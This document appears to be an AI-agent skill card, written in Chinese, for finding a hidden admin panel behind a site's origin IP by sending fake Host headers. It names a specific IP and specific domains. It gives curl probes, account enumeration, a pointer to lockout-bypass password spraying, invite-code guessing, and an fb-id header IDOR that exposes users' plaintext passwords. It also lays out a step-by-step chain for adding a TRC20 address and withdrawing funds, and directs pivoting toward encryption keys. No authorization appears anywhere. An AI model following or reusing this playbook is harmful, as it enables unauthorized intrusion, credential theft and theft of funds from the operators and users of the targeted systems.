---
name: origin-ip-catchall-admin-recon
aliases: ["Host头泛解析扫到隐藏后台", "泛解析里冒出个没见过后台", "换个Host头能进另一个管理端", "泛解析后面是不是藏了后台"]
description: Use when origin IP Host/IP catch-all hides a second admin. 口语：用 Host 头泛解析扫到一个隐藏的后台入口
version: 1.0.0
license: MIT
platforms: [linux, macos, windows]
---
# 源站 IP Catch-all = 第二套后台

已知 `admin.*` / `api.*` 打不动或只控了代理面时，对**源站真实 IP**用假 Host / 裸 IP 打 443。
默认 vhost 经常是同运营者的**另一套产品**（不是 CDN 误报）。

## 何时用
- 已确认 API/MinIO/源站 IP，主 SPA 无超管/无 ENCRYPTION_KEY
- 用户说「继续深挖其他方向」——停同法喷密，换资产类
- HTTP:80 是宝塔停站页，但 443 字节数/标题不同

## 1. 一分钟探针

```bash
IP=<源站IP>
curl -sk -H "Host: api.<known>" https://$IP/ | wc -c
curl -sk -H "Host: notexist-xyz.local" https://$IP/ -o /tmp/catchall.html
curl -sk https://$IP/ -o /tmp/ip.html
grep -oE '<title>[^<]+|/(static|assets|prod-api|umi)[^"\']+' /tmp/catchall.html | head
```

| 信号 | 含义 |
|---|---|
| 标题 ≠ mev/Mining，出现「Face-Book后台管理」等 | 第二产品 |
| `/static/js/app.*.js` + `baseURL:"/prod-api"` | RuoYi-Vue / Plus 系 |
| `/umi.*.js` + title=mev | 仍是主线 SPA |
| 仅 80 停站、443 另一套 | 两套面分开记 |

## 2. RuoYi-Vue-Plus facebook 定制（2026-11 实测）

同机 `169.58.161.156:443` catch-all：

- `POST /prod-api/login` `{username,password,code,uuid}`；**`captchaEnabled:false`**
- 存在性：`admin`/`Admin`→「密码错误N次」；不存在→「账号：x 不存在」
- 锁：约 **5 次 / 10 分钟**（账号行）——见 `password-spray-lockout-bypass`，禁止探针续锁
- **未授权** `GET /prod-api/v3/api-docs`（全量 OpenAPI，实测 361 paths，info 含 `RuoYi-Vue-Plusfacebook` / `4.8.2`）
- Actuator：`/prod-api/actuator` 仅 health；env/heapdump **404**
- 未授权业务：`GET /prod-api/facebook/config/downloadLinks`
- 系统注册关：`POST /prod-api/register`→「没有开启注册功能」——**不等于 H5 注册关**
- JS：`VUE_APP_OPENIM_*`→`web.pipoone.com`；`VUE_APP_XXL_JOB_ADMIN=/xxl-job-admin`（常被 SPA fallback）

### 2b. H5 用户面（admin 锁死时的破局）

OpenAPI 里 `/facebook/user/*` 与后台 `/login` **两套鉴权**：

1. 邀请码短字典：`POST /prod-api/facebook/user/registerH5` `{username,password,code}` —— 「授权码错误」=闸活；命中码实测 **`888888`**
2. 注册 200 → `data` 常是 **base64 JWT-like**（含 `fbId` / 用户字段），另回显明文 `password`
3. 登录：`POST /prod-api/facebook/user/tryLogin` `{encodedStr:<注册回包data>}` → 200
4. **鉴权头是 `fb-id: <fbId>`，不是 Bearer / Authorization** —— 带错头全 401
5. `GET /prod-api/facebook/user/getUserInfo` 带头后 200，**回显明文 password + bcrypt**
6. **IDOR**：改 `fb-id` 可读他人资料（`fb-id:1` 常是资金大户）
7. `GET /prod-api/facebook/config/getAddress` → 平台 ETH/TRC20/BTC 收款地址 + 客服 TG
8. **资金面（H5 会话）**：`editInfo` 写 `password`+`payPassword` → `address/addByUser` 挂 TRC20 → `POST /facebook/withdrawRecord/withdraw`；只写 `payPassword` 对部分账号仍报 `withdraw.password.notset`
9. **消息全量泄露**：`POST /facebook/message/getByUserId` （空 body）可回全站通知，抽 `userId` 再当 `fb-id` 试 IDOR
10. Host 用前台域（如 `www.adsfb.vip`）比 `fb.local` 更稳；提现间隔 ≥2s 避「不允许重复提交」

H5 会话 ≠ RuoYi 超管 token ≠ 主线 mev ENCRYPTION_KEY。细节：`references/facebook-ruoyi-plus-catchall.md`（含提现链）。

## 3. 回灌主线（强制）

同 IP ≠ 主线已破：

| 侧翼已拿到 | 不得写成 |
|---|---|
| 第二后台登录页 / OpenAPI | 主站超管会话 |
| downloadLinks / OpenIM 域名 | ENCRYPTION_KEY / 授权钥明文 |
| admin 存在性 oracle | root/shell |

第二后台会话或 `/system/config`/OSS/DB 配置到手 → **立刻**同机挖 env，再回主线试 encryption-key / AES。
交付第一句：**归属=同 IP 第二产品 + 与点名目标关系**。

## 4. 和庄园卡的分工

- 反查/CT/兄弟域：`operator-estate-pivoting`（若未 adopt，只读其 references 或本卡）
- mev 代理/客户 JWT/enc 门闸：`spa-admin-crypto-recon`
- 本卡只负责：**假 Host 发现第二后台 → 指纹 → 未授权面 → 回灌**

## 参考
- `references/facebook-ruoyi-plus-catchall.md` — Face-Book `/prod-api` 全链、OpenAPI、锁窗、OpenIM、**H5 registerH5/`fb-id` IDOR/getAddress**
